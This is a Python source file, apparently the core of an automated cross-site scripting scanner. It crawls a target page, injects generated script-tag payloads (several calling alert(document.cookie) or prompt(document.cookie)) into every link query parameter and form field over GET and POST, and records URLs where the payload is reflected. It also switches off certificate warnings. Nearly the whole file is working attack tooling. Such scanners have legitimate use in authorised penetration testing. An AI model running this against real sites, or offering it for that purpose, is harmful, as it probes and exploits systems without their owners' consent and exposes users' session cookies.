import requests
from lib.helper.helper import *
from random import randint
from bs4 import BeautifulSoup
from urllib.parse import urljoin,urlparse,parse_qsl,urlencode
from lib.helper.Log import *
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Links with these schemes are never scanned
SKIP_SCHEMES=("mailto:","tel:","javascript:","data:","sms:","#")

class core:
	
	@classmethod
	def generate(self,eff):		
		FUNCTION=[
			"prompt(5000/200)",
			"alert(6000/3000)",
			"alert(document.cookie)",
			"prompt(document.cookie)",
			"console.log(5000/3000)"
		]
		if eff == 1:
			return "<script/>"+FUNCTION[randint(0,4)]+"<\\script\\>"
		
		elif eff == 2:
			return "<\\script/>"+FUNCTION[randint(0,4)]+"<\\script>"	
			
		elif eff == 3:
			return "<\\script\\> "+FUNCTION[randint(0,4)]+"<//script>"
			
		elif eff == 4:
			return "<script>"+FUNCTION[randint(0,4)]+"<\\script/>"
			
		elif eff == 5:
			return "<script>"+FUNCTION[randint(0,4)]+"<//script>"
			
		elif eff == 6:
			return "<script>"+FUNCTION[randint(0,4)]+"</script>"

	@classmethod
	def save(self,url):
		with open("xss.txt","a") as f:
			f.write(str(url)+"\n\n")

	@classmethod
	def scan_forms(self,method):
		"""Inject the payload in every form that uses the given method ('get' or 'post')."""
		bsObj=BeautifulSoup(self.body,"html.parser")
		
		for form in bsObj.find_all("form"):
			if form.get("method","get").lower().strip() != method:
				continue
			
			action=form.get("action") or self.url
			target=urljoin(self.url,action)
			Log.warning("Target have form with "+method.upper()+" method: "+C+target)
			Log.info("Collecting form input key.....")
			
			keys={}
			for key in form.find_all(["input","textarea"]):
				name=key.get("name")
				if not name:
					continue
				
				if key.get("type","").lower() in ("submit","button","image","reset"):
					Log.info("Form key name: "+G+name+N+" value: "+G+"<Submit Confirm>")
					keys.update({name:key.get("value") or name})
				else:
					Log.info("Form key name: "+G+name+N+" value: "+G+self.payload)
					keys.update({name:self.payload})
			
			if not keys:
				Log.info("Form has no named inputs, ignoring")
				continue
			
			Log.info("Sending payload ("+method.upper()+") method...")
			try:
				if method == "post":
					req=self.session.post(target,data=keys,timeout=TIMEOUT)
				else:
					req=self.session.get(target,params=keys,timeout=TIMEOUT)
			except requests.exceptions.RequestException as e:
				Log.high("Internal error: "+str(e))
				continue
			
			if self.payload in req.text:
				Log.high("Detected XSS ("+method.upper()+") at "+req.url)
				self.save(req.url)
				Log.high(method.upper()+" data: "+str(keys))
			else:
				Log.info("Parameter page using ("+method.upper()+") payloads but not 100% yet...")

	@classmethod
	def post_method(self):
		self.scan_forms("post")
	
	@classmethod
	def get_method_form(self):
		self.scan_forms("get")
		
	@classmethod
	def get_method(self):
		bsObj=BeautifulSoup(self.body,"html.parser")
		links=bsObj.find_all("a",href=True)
		for a in links:
			url=a["href"].strip()
			if url == "" or url.lower().startswith(SKIP_SCHEMES):
				continue
			
			base=urljoin(self.url,url)
			parsed=urlparse(base)
			if parsed.scheme not in ("http","https"):
				Log.info("URL is not an HTTP url, ignoring")
				continue
			
			params=parse_qsl(parsed.query,keep_blank_values=True)
			if not params:
				continue
			
			Log.warning("Found link with query: "+G+parsed.query+N+" Maybe a vuln XSS point")
			
			# First parameter only
			first=[(params[0][0],self.payload)]+params[1:]
			test=parsed._replace(query=urlencode(first),fragment="").geturl()
			# Every parameter
			query_all=parsed._replace(query=urlencode({k:self.payload for k,_ in params}),fragment="").geturl()
			
			Log.info("Query (GET) : "+test)
			Log.info("Query (GET) : "+query_all)
			
			found=False
			for target in (test,query_all):
				try:
					_respon=self.session.get(target,timeout=TIMEOUT)
				except requests.exceptions.RequestException as e:
					Log.high("Internal error: "+str(e))
					continue
				if self.payload in _respon.text:
					Log.high("Detected XSS (GET) at "+_respon.url)
					self.save(_respon.url)
					found=True
					break
			
			if not found:
				Log.info("Parameter page using (GET) payloads but not 100% yet...")
	
	@classmethod
	def main(self,url,proxy,headers,payload,cookie,method=2):
	
		print(W+"*"*15)
		self.payload=payload
		self.url=url
		
		try:
			self.session=session(proxy,headers,cookie)
		except ValueError as e:
			Log.high("Internal error: "+str(e))
			return
		
		Log.info("Checking connection to: "+Y+url)	
		try:
			ctr=self.session.get(url,timeout=TIMEOUT)
			self.body=ctr.text
		except Exception as e:
			Log.high("Internal error: "+str(e))
			return
		
		if ctr.status_code >= 400:
			Log.info("Connection failed "+G+str(ctr.status_code))
			return 
		else:
			Log.info("Connection estabilished "+G+str(ctr.status_code))
		
		if method >= 2:
			self.post_method()
			self.get_method()
			self.get_method_form()
			
		elif method == 1:
			self.post_method()
			
		elif method == 0:
			self.get_method()
			self.get_method_form()
